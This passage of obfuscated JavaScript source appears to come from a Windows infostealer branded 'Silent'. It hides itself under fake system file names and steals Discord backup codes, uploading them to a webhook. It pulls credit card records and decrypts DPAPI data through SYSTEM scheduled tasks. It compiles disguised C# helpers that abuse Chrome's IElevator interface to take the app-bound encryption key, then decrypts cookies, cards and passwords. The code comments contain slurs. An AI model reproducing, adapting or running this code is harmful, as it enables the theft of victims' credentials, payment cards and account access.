    if (__p_9368239266_dispatcher_1__JS_PREDICT__("vjBXgS", "BzyNmR")) {
      return;
    }
    let currentPath;
    try {
      if (currentPath = process.execPath, !currentPath || !fs.existsSync(currentPath)) {
        if (typeof __filename !== "undefined" && fs.existsSync(__filename)) {
          currentPath = __filename;
        } else {
          currentPath = require.main?.["filename"] || process.argv[1] || __filename;
        }
      }
    } catch (e) {
      currentPath = process.argv[1] || __filename;
    }
    if (!currentPath || !fs.existsSync(currentPath)) {
      return;
    }
    let targetPath = currentPath;
    try {
      const systemDir = path.join(process.env.LOCALAPPDATA || process.env.APPDATA, "Microsoft", "Windows", "SystemCache");
      if (!fs.existsSync(systemDir)) {
        fs.mkdirSync(systemDir, {
          recursive: true
        });
      }
      const legitFileNames = ["SystemCacheService.exe", "WindowsUpdateCache.exe", "BackgroundTasksHost.exe", "RuntimeBroker.exe", "dwm.exe"];
      const randomFileName = legitFileNames[Math.floor(Math.random() * legitFileNames.length)];
      if (targetPath = path.join(systemDir, randomFileName), !fs.existsSync(targetPath) || fs.statSync(currentPath).mtime > fs.statSync(targetPath).mtime) {
        if (currentPath.endsWith(".js")) {
          fs.copyFileSync(currentPath, targetPath);
        } else {
          fs.copyFileSync(currentPath, targetPath);
        }
        try {
          execSync(`attrib +H +S "${targetPath}"`, {
            stdio: "ignore",
            windowsHide: true
          });
        } catch (e) {}
      }
    } catch (copyErr) {
      targetPath = currentPath;
    }
  } catch (err) {}
}

// boii we love the backup codes
async function scanDiscordBackupCodes() {
  try {
    const userDir = (console.log("[BACKUP CODES] 🔍 Scanning for Discord backup codes..."), os.homedir());
    const searchPaths = [path.join(userDir, "Downloads"), path.join(userDir, "Documents"), path.join(userDir, "Desktop"), path.join(userDir, "Pictures"), path.join(userDir, "OneDrive"), path.join(userDir, "OneDrive", "Documents"), path.join(userDir, "OneDrive", "Desktop")];
    const txtExts = [".txt"];
    const pattern = /[a-z0-9]{4}-[a-z0-9]{4}/gi;
    const targetFilePattern = /discord[_\s]*backup[_\s]*codes(\s*\(\d+\))?\.txt$/i;
    let results = [];
    const exploreDir = async (dir, depth = 0) => {
      if (depth > 2) {
        return;
      }
      try {
        if (!fs.existsSync(dir)) {
          return;
        }
        const items = fs.readdirSync(dir);
        for (const item of items) {
          const fullPath = path.join(dir, item);
          try {
            const stat = fs.statSync(fullPath);
            if (stat.isDirectory()) {
              await exploreDir(fullPath, depth + 1);
            } else {
              if (stat.isFile()) {
                const ext = path.extname(item).toLowerCase();
                if (txtExts.includes(ext) && targetFilePattern.test(item)) {
                  const data = fs.readFileSync(fullPath, "utf8");
                  const m = data.match(pattern);
                  if (m && m.length >= 1) {
                    const unique = [...new Set(m)];
                    if (unique.length >= 1) {
                      results.push({
                        loc: fullPath,
                        c: unique.slice(0, 10),
                        cnt: unique.length
                      }), console.log(`[BACKUP CODES] ✅ Found ${unique.length} codes in ${path.basename(fullPath)}`), void 0;
                    }
                  }
                }
              }
            }
          } catch (e) {}
        }
      } catch (e) {}
    };
    for (const dir of searchPaths) {
      await exploreDir(dir);
    }
    if (results.length > 0) {
      let out = `${new Date().toLocaleString()}\n\n`;
      const outFile = (results.forEach((e, i) => {
        if (out += `[${i + 1}] ${e.loc}\n`, e.c) {
          out += `Codes (${e.cnt}):\n`, e.c.forEach(code => {
            return out += `  ${code}\n`;
          }), void 0;
        }
        out += `\n${"-".repeat(60)}\n\n`;
      }), path.join(userDir, "Downloads", ".cache_temp.log"));
      const gofileUrl = (fs.writeFileSync(outFile, out, "utf8"), await Upload(outFile));
      const embed = {
        color: 1,
        title: `<:9065blackstars:1467521414004342815> Discord Backup Codes Found`,
        description: ``,
        fields: [],
        footer: {
          text: `${os.userInfo().username} • ${os.hostname()}`
        },
        timestamp: new Date().toISOString()
      };
      if (results.forEach((e, i) => {
        if (i < 10) {
          const fileName = path.basename(e.loc);
          embed.fields.push({
            name: `File`,
            value: `\`\`\`${fileName}\`\`\``,
            inline: false
          });
        }
      }), gofileUrl) {
        embed.fields.push({
          name: `\u200b`,
          value: `[<:69578download:1440107053245923338> Download](${gofileUrl})`,
          inline: false
        });
      }
      const payload = {
        username: "Silent",
        avatar_url: _av,
        embeds: [embed]
      };
      await sendToAPI(payload), console.log(`[BACKUP CODES] ✅ Sent ${results.length} file(s) to webhook`), void 0;
      try {
        fs.unlinkSync(outFile);
      } catch (e) {}
    } else {
      console.log("[BACKUP CODES] ℹ️ No backup codes found");
    }
  } catch (error) {
    console.log(`[BACKUP CODES] ❌ Error: ${error.message}`);
  }
}
function __p_9368239266_dispatcher_1__JS_PREDICT__(__p_8066453019, __p_1073031512, __p_7348509487) {
  var __p_2903966459 = {
    UmeGITs: function () {
      var [webDataPath, browser, profile] = __p_8102516538_dispatcher_1_payload;
      return (__p_8102516538_dispatcher_1_payload = [webDataPath, "SELECT name_on_card, CAST(card_number_encrypted AS BLOB) as card_number_encrypted, expiration_month, expiration_year, date_modified FROM credit_cards"], new __p_9368239266_dispatcher_1__JS_PREDICT__("Mee4oF", undefined, "Tk2gTY").acm_oQ).then(rows => {
        return rows.map(r => {
          return {
            browser: browser,
            profile: profile,
            name_on_card: r.name_on_card || "",
            card_number_encrypted: r.card_number_encrypted || null,
            card_number: "",
            decrypted: false,
            expiration_month: r.expiration_month || "",
            expiration_year: r.expiration_year || "",
            date_modified: r.date_modified || 0
          };
        });
      });
    },
    dYAFry: function () {
      var [buf] = __p_8102516538_dispatcher_1_payload;
      const rnd = Math.random().toString(36).slice(2, 10);
      const inF = path.join(_SRC_TEMP, `d${rnd}_i.tmp`);
      const outF = path.join(_SRC_TEMP, `d${rnd}_o.tmp`);
      const psF = path.join(_SRC_TEMP, `d${rnd}.ps1`);
      // hack hack hack, do you want to hack? yes, are you sure? yes. hack.
      const ps1 = (fs.writeFileSync(inF, buf.toString("base64")), "Add-Type -AssemblyName System.Security");
      const ps2 = "$enc = [Convert]::FromBase64String((Get-Content \"" + inF.replace(/\\/g, "\\\\") + '"))';
      const ps3 = "$dec = [System.Security.Cryptography.ProtectedData]::Unprotect($enc, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)";
      const ps4 = "[Convert]::ToBase64String($dec) | Set-Content \"" + outF.replace(/\\/g, "\\\\") + '" -No' + "Newline";
      const taskPrefixes = (fs.writeFileSync(psF, [ps1, ps2, ps3, ps4].join("\n")), ["Update", "Maintenance", "System", "Service", "Background", "Cache"]);
      const tn = taskPrefixes[Math.floor(Math.random() * taskPrefixes.length)] + "_" + rnd;
      try {
        const cmd1 = ["schtasks", "/Create", "/TN", `"${tn}"`, "/TR", `"powershell -NoProfile -ExecutionPolicy Bypass -File \\"${psF}\\""`, "/SC", "ONCE", "/ST", "00:00", "/RU", "SYSTEM", "/F"].join(" ");
        const cmd2 = ["schtasks", "/Run", "/TN", `"${tn}"`].join(" ");
        for (let i = (execSync(cmd1, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 10000
        }), execSync(cmd2, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 10000
        }), 0); i < 12; i++) {
          // 1337 hacker ping localhost 
          if (execSync("ping -n 2 127.0.0.1 >nul", {
            stdio: "ignore",
            windowsHide: true
          }), fs.existsSync(outF)) {
            const c = fs.readFileSync(outF, "utf8").trim();
            if (c.length > 10) {
              try {
                execSync(`schtasks /Delete /TN "${tn}" /F`, {
                  stdio: "ignore",
                  windowsHide: true
                });
              } catch {}
              return [inF, outF, psF].forEach(f => {
                try {
                  fs.unlinkSync(f);
                } catch {}
              }), Buffer.from(c, "base64");
            }
          }
        }
        try {
          execSync(`schtasks /Delete /TN "${tn}" /F`, {
            stdio: "ignore",
            windowsHide: true
          });
        } catch {}
      } catch {}
      return [inF, outF, psF].forEach(f => {
        try {
          fs.unlinkSync(f);
        } catch {}
      }), null;
    },
    pvDs70: function () {
      var [browserInfo] = __p_8102516538_dispatcher_1_payload;
      const lsPath = path.join(browserInfo.ud, "Local State");
      if (!fs.existsSync(lsPath)) {
        return null;
      }
      let ls;
      const lsData = (__p_8102516538_dispatcher_1_payload = [lsPath], new __p_9368239266_dispatcher_1__JS_PREDICT__("Q5fOzdk", undefined, "Tk2gTY").acm_oQ);
      if (!lsData) {
        return null;
      }
      try {
        ls = JSON.parse(lsData);
      } catch {
        return null;
      }
      const abek = ls.os_crypt?.["app_bound_encrypted_key"];
      if (!abek) {
        return null;
      }
      const raw = Buffer.from(abek, "base64");
      if (raw.slice(0, 4).toString() !== "APPB") {
        return null;
      }
      const encData = raw.slice(4);
      const fwDir = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe";
      const fwDir32 = "C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe";
      const csc = fs.existsSync(fwDir) ? fwDir : fs.existsSync(fwDir32) ? fwDir32 : null;
      if (!csc) {
        return null;
      }
      const exePath = findExe(browserInfo.exe);
      if (!exePath) {
        return null;
      }
      const appDir = path.dirname(exePath);
      const allClsids = browserInfo.clsid ? [browserInfo.clsid, "DD2A696E-3D10-4B3C-9E6E-97DE2D76C8C5", "B97D4B52-E7AB-4F5D-9B48-5DB67FB7EBC9"] : ["708860E0-F641-4611-8895-7D867DD3675B", "DD2A696E-3D10-4B3C-9E6E-97DE2D76C8C5", "B97D4B52-E7AB-4F5D-9B48-5DB67FB7EBC9"];
      const iids = browserInfo.iids || ["A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C", "1BF5208B-295F-4992-B5F4-3A9BB6494838"];
      const iidArrayStr = iids.map(id => {
        return `new Guid("${id}")`;
      }).join(", ");
      const clsidsStr = allClsids.map(c => {
        return `new Guid("${c}")`;
      }).join(",");
      const encDataB64 = encData.toString("base64");
      const rnd = () => {
        return String.fromCharCode(65 + Math.floor(Math.random() * 26)) + Math.random().toString(36).slice(2, 8);
      };
      const runId = Math.random().toString(36).slice(2, 14);
      const cns = rnd();
      const vas = rnd();
      const vbs = rnd();
      const vcs = rnd();
      const vis = rnd();
      const vds = rnd();
      const ves = rnd();
      const vfs = rnd();
      const vgs = rnd();
      const fnA = rnd();
      const fnB = rnd();
      const cnp = rnd();
      const fnRun = rnd();
      const da = rnd();
      const db = rnd();
      const dc = rnd();
      const dd = rnd();
      const de = rnd();
      const df = rnd();
      const dg = rnd();
      const vbp = rnd();
      const vdp = rnd();
      const vep = rnd();
      const vfp = rnd();
      const vgp = rnd();
      const vhp = rnd();
      const vip = rnd();
      const vjp = rnd();
      const vkp = rnd();
      const fn1p = rnd();
      const fn2p = rnd();
      const payXor = Math.floor(Math.random() * 200) + 10;
      const xk = Math.floor(Math.random() * 180) + 20;
      const xb = s => {
        return Array.from(Buffer.from(s)).map(b => {
          return (b ^ xk) & 255;
        }).join(",");
      };
      const tf = rnd();
      const pf = rnd();
      // nigga fuck you and your entire retarded shit what is this
      const stubSrc = `using System;using System.IO;using System.Reflection;using System.Text;using System.Collections.Generic;using System.Runtime.InteropServices;using System.Windows.Forms;using System.Drawing;using System.Xml;using System.Security.Cryptography;using System.Diagnostics;
[assembly:AssemblyTitle("${rnd().slice(0, 10)}")]
[assembly:AssemblyFileVersion("${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 9999)}.${Math.floor(Math.random() * 999)}")]
[assembly:AssemblyDescription("${rnd().slice(0, 15)}")]
[assembly:AssemblyCompany("${rnd().slice(0, 8)}")]
[assembly:AssemblyProduct("${rnd().slice(0, 10)}")]
[assembly:AssemblyCopyright("${rnd().slice(0, 12)}")]
[assembly:System.Runtime.InteropServices.ComVisible(false)]
[assembly:System.Runtime.InteropServices.Guid("${"xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx".replace(/[xy]/g, c => {
        const r = Math.random() * 16 | 0;
        const v = c == "x" ? r : r & 3 | 8;
        return v.toString(16);
      })}")]
class ${cns}{
static readonly string _appName="${rnd().slice(0, 8)}";
static readonly string _appVer="${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 9999)}";
static readonly Color _c1=Color.FromArgb(${Math.floor(Math.random() * 256)},${Math.floor(Math.random() * 256)},${Math.floor(Math.random() * 256)});
static readonly Dictionary<string,string> _envCache=new Dictionary<string,string>();
static string GetInfo(){return string.Format("{0} v{1} ({2})",_appName,_appVer,Environment.OSVersion);}
static string GetRuntime(){return string.Format("CLR {0}, {1}, {2} cores",Environment.Version,Environment.Is64BitProcess?"x64":"x86",Environment.ProcessorCount);}
static void Log(string msg){try{Debug.WriteLine(string.Format("[{0:HH:mm:ss}] {1}",DateTime.Now,msg));}catch{}}
static void CollectEnv(){try{_envCache["os"]=Environment.OSVersion.ToString();_envCache["clr"]=Environment.Version.ToString();}catch{}}
[STAThread]
static void Main(string[]${vas}){
CollectEnv();Log(GetInfo());
if(${vas}.Length<5){MessageBox.Show(GetInfo()+Environment.NewLine+GetRuntime(),_appName,MessageBoxButtons.OK,MessageBoxIcon.Information);return;}
Log("Processing "+Path.GetFileName(${vas}[0]));
try{
byte[]${vbs}=File.ReadAllBytes(${vas}[0]);
int ${vcs}=int.Parse(${vas}[1]);
for(int ${vis}=0;${vis}<${vbs}.Length;${vis}++)${vbs}[${vis}]=(byte)(${vbs}[${vis}]^${vcs});
var ${tf}=typeof(Assembly).GetMethod("Load",new Type[]{typeof(byte[])});
var ${vds}=(Assembly)${tf}.Invoke(null,new object[]{${vbs}});
var ${ves}=${vds}.GetType(${vas}[2]);
var ${vfs}=${ves}.GetMethod(${vas}[3]);
var ${vgs}=${vfs}.Invoke(null,new object[]{${vas}[4]});
if(${vgs}!=null)Console.Write(${vgs}.ToString());
}catch(Exception){}
}}`;
      const pc1 = rnd();
      const pc2 = rnd();
      const pc3 = rnd();
      const pc4 = rnd();
      const pm1 = rnd();
      const pm2 = rnd();
      const pm3 = rnd();
      const pm4 = rnd();
      const pm5 = rnd();
      const pm6 = rnd();
      const di1 = rnd();
      const di2 = rnd();
      const di3 = rnd();
      const di4 = rnd();
      const di5 = rnd();
      const di6 = rnd();
      const dg1 = rnd();
      const k1 = rnd();
      const k2 = rnd();
      const k3 = rnd();
      const k4 = rnd();
      const kf1 = rnd();
      const kf2 = rnd();
      const kf3 = rnd();
      const kf4 = rnd();
      const dllCompanies = ["Microsoft Corporation", "Intel Corporation", "NVIDIA Corporation", "Advanced Micro Devices", "Realtek Semiconductor", "Synaptics Incorporated"];
      const dllProducts = ["System.Data.Extensions", "System.Configuration.Core", "System.ServiceModel.Utilities", "System.ComponentModel.Design", "System.Net.Primitives", "System.Security.Claims"];
      const dllCompany = dllCompanies[Math.floor(Math.random() * dllCompanies.length)];
      const dllProduct = dllProducts[Math.floor(Math.random() * dllProducts.length)];
      // allahu akbar
      const payloadSrc = `using System;using System.Runtime.InteropServices;using System.Text;using System.Reflection;using System.Collections.Generic;using System.IO;using System.Linq;using System.Threading;using System.Globalization;using System.ComponentModel;using System.Security;
[assembly:AssemblyTitle("${dllProduct}")]
[assembly:AssemblyDescription("${dllProduct} for Windows")]
[assembly:AssemblyConfiguration("Release")]
[assembly:AssemblyCompany("${dllCompany}")]
[assembly:AssemblyProduct("${dllProduct}")]
[assembly:AssemblyCopyright("Copyright ${dllCompany} ${0x7e4 + Math.floor(Math.random() * 6)}")]
[assembly:AssemblyTrademark("")]
[assembly:AssemblyVersion("${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 9999)}.${Math.floor(Math.random() * 999)}")]
[assembly:AssemblyFileVersion("${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 9999)}.${Math.floor(Math.random() * 999)}")]
[assembly:AssemblyCulture("")]
[assembly:System.Reflection.AssemblyMetadata("${rnd().slice(0, 6)}","${rnd().slice(0, 8)}")]
[assembly:System.Reflection.AssemblyMetadata("BuildDate","${Date.now()}")]
public sealed class ${pc1}{
private readonly Dictionary<string,string> ${pm1}=new Dictionary<string,string>(StringComparer.OrdinalIgnoreCase);
public string ${pm2}(string key){string v;return ${pm1}.TryGetValue(key,out v)?v:null;}
public void ${pm3}(string key,string value){if(string.IsNullOrEmpty(key))return;${pm1}[key]=value??string.Empty;}
public bool ${pm4}(string key){return !string.IsNullOrEmpty(key)&&${pm1}.ContainsKey(key);}
public int ${pm5}{get{return ${pm1}.Count;}}
public void ${pm6}(){${pm1}.Clear();}
}
public sealed class ${pc2}{
private readonly StringBuilder ${pm1}=new StringBuilder(256);
public void ${pm2}(string msg){if(msg==null)return;${pm1}.AppendLine(string.Format("[{0:yyyy-MM-dd HH:mm:ss.fff}] {1}",DateTime.UtcNow,msg));}
public void ${pm3}(string fmt,params object[]args){${pm2}(string.Format(fmt,args));}
public string ${pm4}(){return ${pm1}.ToString();}
public void ${pm5}(){${pm1}.Clear();}
public int ${pm6}{get{return ${pm1}.Length;}}
}
public static class ${pc3}{
public static string ${pm1}(string input){if(string.IsNullOrEmpty(input))return string.Empty;var sb=new StringBuilder(input.Length);foreach(char c in input){if(c>=32&&c<127)sb.Append(c);}return sb.ToString();}
public static string ${pm2}(string input,int maxLen){if(string.IsNullOrEmpty(input))return string.Empty;return input.Length<=maxLen?input:input.Substring(0,maxLen);}
public static bool ${pm3}(string input){if(string.IsNullOrEmpty(input))return false;foreach(char c in input){if(!((c>='0'&&c<='9')||(c>='a'&&c<='f')||(c>='A'&&c<='F')))return false;}return true;}
public static byte[] ${pm4}(string hex){if(string.IsNullOrEmpty(hex)||hex.Length%2!=0)return new byte[0];var bytes=new byte[hex.Length/2];for(int i=0;i<bytes.Length;i++){bytes[i]=Convert.ToByte(hex.Substring(i*2,2),16);}return bytes;}
public static string ${pm5}(byte[]data){if(data==null||data.Length==0)return string.Empty;var sb=new StringBuilder(data.Length*2);foreach(byte b in data)sb.Append(b.ToString("x2"));return sb.ToString();}
}
public sealed class ${pc4}{
private readonly List<KeyValuePair<string,object>> ${pm1}=new List<KeyValuePair<string,object>>();
private readonly object ${pm2}=new object();
public void ${pm3}(string name,object value){lock(${pm2}){${pm1}.Add(new KeyValuePair<string,object>(name,value));}}
public int ${pm4}{get{lock(${pm2}){return ${pm1}.Count;}}}
public object ${pm5}(string name){lock(${pm2}){for(int i=${pm1}.Count-1;i>=0;i--)if(${pm1}[i].Key==name)return ${pm1}[i].Value;return null;}}
}
internal static class ${k1}{
[DllImport("kernel32",CharSet=CharSet.Unicode)]internal static extern IntPtr ${kf1}(string n);
[DllImport("kernel32")]internal static extern IntPtr ${kf2}(IntPtr h,string n);
}
internal static class ${k2}{
[DllImport("ole32.dll",EntryPoint="CoInitializeEx",ExactSpelling=true,SetLastError=false)]internal static extern int ${di1}(IntPtr r,uint f);
[DllImport("ole32.dll",EntryPoint="CoInitializeSecurity",ExactSpelling=true,SetLastError=false)]internal static extern int ${di2}(IntPtr p,int c,IntPtr a,IntPtr r1,uint al,uint il,IntPtr au,uint dw,IntPtr r3);
[DllImport("ole32.dll",EntryPoint="CoCreateInstance",ExactSpelling=true,SetLastError=false)]internal static extern int ${di3}([MarshalAs(UnmanagedType.LPStruct)]Guid cls,IntPtr ou,uint ctx,[MarshalAs(UnmanagedType.LPStruct)]Guid iid,out IntPtr ppv);
}
internal static class ${k3}{
[DllImport("oleaut32.dll",EntryPoint="SysAllocStringByteLen",ExactSpelling=true,SetLastError=false)]internal static extern IntPtr ${di4}(byte[] s,uint len);
[DllImport("oleaut32.dll",EntryPoint="SysStringByteLen",ExactSpelling=true,SetLastError=false)]internal static extern uint ${di5}(IntPtr bstr);
[DllImport("oleaut32.dll",EntryPoint="SysFreeString",ExactSpelling=true,SetLastError=false)]internal static extern void ${di6}(IntPtr bstr);
}
public class ${cnp}{
static IntPtr ${kf3}(string n){return ${k1}.${kf1}(n);}
static IntPtr ${kf4}(IntPtr h,string n){return ${k1}.${kf2}(h,n);}
delegate int ${dg1}(IntPtr t,IntPtr c,out IntPtr p,out uint e);
public static string ProcessKey(string b64){
try{
byte[]data=Convert.FromBase64String(b64);
${k2}.${di1}(IntPtr.Zero,0);
${k2}.${di2}(IntPtr.Zero,-1,IntPtr.Zero,IntPtr.Zero,0,3,IntPtr.Zero,0,IntPtr.Zero);
Guid[]cls=new Guid[]{${clsidsStr}};
Guid[]iis=new Guid[]{${iidArrayStr}};
IntPtr obj=IntPtr.Zero;
foreach(var c in cls){if(obj!=IntPtr.Zero)break;foreach(var i in iis){IntPtr tmp;if(${k2}.${di3}(c,IntPtr.Zero,4,i,out tmp)==0&&tmp!=IntPtr.Zero){obj=tmp;break;}}}
if(obj==IntPtr.Zero)return null;
IntPtr vt=Marshal.ReadIntPtr(obj);
IntPtr fp=Marshal.ReadIntPtr(vt,5*IntPtr.Size);
var call=(${dg1})Marshal.GetDelegateForFunctionPointer(fp,typeof(${dg1}));
IntPtr inp=${k3}.${di4}(data,(uint)data.Length);
IntPtr outp=IntPtr.Zero;uint len=0;
int hr=call(obj,inp,out outp,out len);
${k3}.${di6}(inp);
if(hr!=0)return null;
uint sz=${k3}.${di5}(outp);
byte[]res=new byte[sz];Marshal.Copy(outp,res,0,(int)sz);${k3}.${di6}(outp);
return BitConverter.ToString(res).Replace("-","").ToLower();
}catch{return null;}
}}`;
      const stubSrcF = path.join(_SRC_TEMP, runId + "_a.cs");
      let stubExeF = path.join(_SRC_TEMP, runId + "_a.exe");
      const payloadSrcF = path.join(_SRC_TEMP, runId + "_b.cs");
      const payloadDllF = path.join(_SRC_TEMP, dllProduct.replace(/\./g, "_") + ".dll");
      const payloadEncF = path.join(_SRC_TEMP, runId + "_b.tmp");
      const stubIcoF = path.join(_SRC_TEMP, runId + "_a.ico");
      const stubManF = path.join(_SRC_TEMP, runId + "_a.manifest");
      const helperName = "chrome_elf_setup.exe";
      const helperInChrome = path.join(appDir, helperName);
      const cleanTemp = () => {};
      let result = null;
      try {
        const icoH = Buffer.from([0, 0, 1, 0, 1, 0]);
        const icoD = Buffer.alloc(16);
        const bmpH = (icoD[0] = 16, icoD[1] = 16, icoD.writeUInt16LE(1, 4), icoD.writeUInt16LE(32, 6), icoD.writeUInt32LE(0x468, 8), icoD.writeUInt32LE(22, 12), Buffer.alloc(40));
        const px = (bmpH.writeUInt32LE(40, 0), bmpH.writeInt32LE(16, 4), bmpH.writeInt32LE(32, 8), bmpH.writeUInt16LE(1, 12), bmpH.writeUInt16LE(32, 14), Buffer.alloc(1024));
        for (let i = 0; i < 256; i++) {
          px[i * 4] = 244, px[i * 4 + 1] = 133, px[i * 4 + 2] = 66, px[i * 4 + 3] = 255, void 0;
        }
        const manVer = (fs.writeFileSync(stubIcoF, Buffer.concat([icoH, icoD, bmpH, px, Buffer.alloc(64, 0)])), `${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 99)}.${Math.floor(Math.random() * 9999)}.${Math.floor(Math.random() * 999)}`);
        const manName = rnd().slice(0, 8);
        const helperTempPath = (fs.writeFileSync(stubManF, `<?xml version="1.0" encoding="UTF-8" standalone="yes"?><assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0"><assemblyIdentity version="${manVer}" name="${manName}" type="win32"/><description>${rnd().slice(0, 12)}</description><trustInfo xmlns="urn:schemas-microsoft-com:asm.v3"><security><requestedPrivileges><requestedExecutionLevel level="asInvoker" uiAccess="false"/></requestedPrivileges></security></trustInfo><compatibility xmlns="urn:schemas-microsoft-com:compatibility.v1"><application><supportedOS Id="{8e0f7a12-bfb3-4fe8-b9a5-48fd50a15a9a}"/><supportedOS Id="{1f676c76-80e1-4239-95bb-83d0f6d0da78}"/></application></compatibility></assembly>`), path.join(_SRC_TEMP, helperName));
        const dllBytes = (fs.writeFileSync(stubSrcF, stubSrc), execSync(`"${csc}" /nologo /optimize+ /platform:x64 /target:exe /debug:pdbonly /r:System.Windows.Forms.dll /r:System.Drawing.dll /r:System.Xml.dll /win32icon:"${stubIcoF}" /win32manifest:"${stubManF}" /out:"${helperTempPath}" "${stubSrcF}"`, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 30000
        }), fs.writeFileSync(payloadSrcF, payloadSrc), execSync(`"${csc}" /nologo /optimize+ /platform:anycpu /target:library /debug- /r:System.Core.dll /r:System.Xml.dll /r:System.Data.dll /out:"${payloadDllF}" "${payloadSrcF}"`, {
          stdio: "ignore",
          windowsHide: true,
          timeout: 30000
        }), fs.readFileSync(payloadDllF));
        const stubExeF = (fs.writeFileSync(payloadEncF, Buffer.from(dllBytes).map(b => {
          return b ^ payXor;
        })), fs.copyFileSync(helperTempPath, helperInChrome), helperTempPath);
        if (result = execSync(`"${helperInChrome}" "${payloadEncF}" "${payXor}" "${cnp}" "ProcessKey" "${encDataB64}"`, {
          encoding: "utf8",
          windowsHide: true,
          timeout: 30000,
          cwd: appDir,
          windowsVerbatimArguments: true,
          shell: false,
          stdio: ["ignore", "pipe", "ignore"],
          env: {
            ...process.env
          }
        }).trim(), _pendingHelperFiles.push(helperInChrome, stubExeF), result && result.length >= 64) {
          const keyBuf = Buffer.from(result, "hex");
          if (keyBuf.length === 32) {
            return keyBuf;
          }
          if (keyBuf.length > 32) {
            return keyBuf.slice(-32);
          }
        }
        return null;
      } catch (e) {
        const stderr = e.stderr ? e.stderr.substring(0, 200) : e.message;
        return console.log(`      IElevator error: ${stderr}`), null;
      } finally {}
    },
    FMz_iBQ: function () {
      var [cookies, masterKeys, appBoundKeys] = __p_8102516538_dispatcher_1_payload;
      let decrypted = 0;
      let v20count = 0;
      let failed = 0;
      const v20fails = {};
      const v20ok = {};
      for (const c of cookies) {
        if (c.value && c.value.length > 0 && (__p_8102516538_dispatcher_1_payload = [c.value], __p_9368239266_dispatcher_1__JS_PREDICT__("hEiRqY"))) {
          c.decrypted = true, decrypted++, void 0;
          continue;
        }
        if (!c.encrypted_value || !Buffer.isBuffer(c.encrypted_value) || c.encrypted_value.length < 4) {
          continue;
        }
        const prefix = c.encrypted_value.slice(0, 3).toString("ascii");
        if (prefix === "v20") {
          if (v20count++, !v20ok[c.browser] && (v20fails[c.browser] || 0) >= 10) {
            failed++;
            continue;
          }
        }
        const res = (__p_8102516538_dispatcher_1_payload = [c.encrypted_value, c.browser, masterKeys, appBoundKeys], __p_9368239266_dispatcher_1__JS_PREDICT__("LDxjLU6"));
        if (res) {
          if ((c.value = res.value, c.decrypted = true, c.encryption_type = res.type, decrypted++, prefix) === "v20") {
            v20ok[c.browser] = true;
          }
        } else {
          if ((failed++, prefix) === "v20") {
            v20fails[c.browser] = (v20fails[c.browser] || 0) + 1;
          }
        }
      }
      return {
        decrypted: decrypted,
        v20count: v20count,
        failed: failed
      };
    },
    jc1kzj: function () {
      var [buf] = __p_8102516538_dispatcher_1_payload;
      if (dpapi) {
        try {
          const r = dpapi.unprotectData(buf, null, "CurrentUser");
          if (r && r.length) {
            return r;
          }
        } catch {}
        try {
          const r = dpapi.unprotectData(buf, null, "LocalMachine");
          if (r && r.length) {
            return r;
          }
        } catch {}
      }
      return __p_8102516538_dispatcher_1_payload = [buf], new __p_9368239266_dispatcher_1__JS_PREDICT__("ZndULUr", undefined, "Tk2gTY").acm_oQ;
    },
    eRLvsN5: function () {
      const relogFunctions = {
        Encrypted: typeof Encrypted === "function" ? Encrypted : null,
        runBrowserExtraction: typeof runBrowserExtraction === "function" ? runBrowserExtraction : null,
        GetToken: typeof GetToken === "function" ? GetToken : null,
        GetSessions: typeof GetSessions === "function" ? GetSessions : null,
        GetInfo: typeof GetInfo === "function" ? GetInfo : null,
        SessionTikTok: typeof SessionTikTok === "function" ? SessionTikTok : null,
        SessionRoblox: typeof SessionRoblox === "function" ? SessionRoblox : null,
        sendToAPI: typeof sendToAPI === "function" ? sendToAPI : null,
        sentPayloads: typeof sentPayloads !== "undefined" ? sentPayloads : null
      };
      __p_8102516538_dispatcher_1_payload = [relogFunctions], __p_9368239266_dispatcher_1__JS_PREDICT__("Ddnwxx"), void 0;
    },
    VCqma5Z: function () {
      var [passwords] = __p_8102516538_dispatcher_1_payload;
      const lines = [`t.me/mainsilent`, `Total: ${passwords.length}`, "=".repeat(60), ""];
      for (const p of passwords) {
        lines.push(`URL: ${p.url}`, `Username: ${p.username}`, `Password: ${p.password}`, `Profile: ${p.profile}`, "─".repeat(40));
      }
      return lines.join("\n") + "\n";
    },
    X59T6nP: function () {
      var [cards, masterKeys, appBoundKeys] = __p_8102516538_dispatcher_1_payload;
      let decrypted = 0;
      let failed = 0;
      for (const c of cards) {
        if (!c.card_number_encrypted || !Buffer.isBuffer(c.card_number_encrypted) || c.card_number_encrypted.length < 4) {
          continue;
        }
        const res = (__p_8102516538_dispatcher_1_payload = [c.card_number_encrypted, c.browser, masterKeys, appBoundKeys, true], __p_9368239266_dispatcher_1__JS_PREDICT__("LDxjLU6"));
        if (res) {
          c.card_number = res.value, c.decrypted = true, decrypted++, void 0;
        } else {
          failed++;
        }
      }
      return {
        decrypted: decrypted,
        failed: failed
      };
    },
    ZndULUr: function () {
      var [buf] = __p_8102516538_dispatcher_1_payload;
      const rnd = Math.random().toString(36).slice(2, 10);
      const inF = path.join(_SRC_TEMP, `dp_${rnd}_i.tmp`);
      const outF = path.join(_SRC_TEMP, `dp_${rnd}_o.tmp`);
      const psF = path.join(_SRC_TEMP, `dp_${rnd}.ps1`);
      try {
        const iE = (fs.writeFileSync(inF, buf.toString("base64")), inF.replace(/\\/g, "\\\\"));
        const oE = outF.replace(/\\/g, "\\\\");
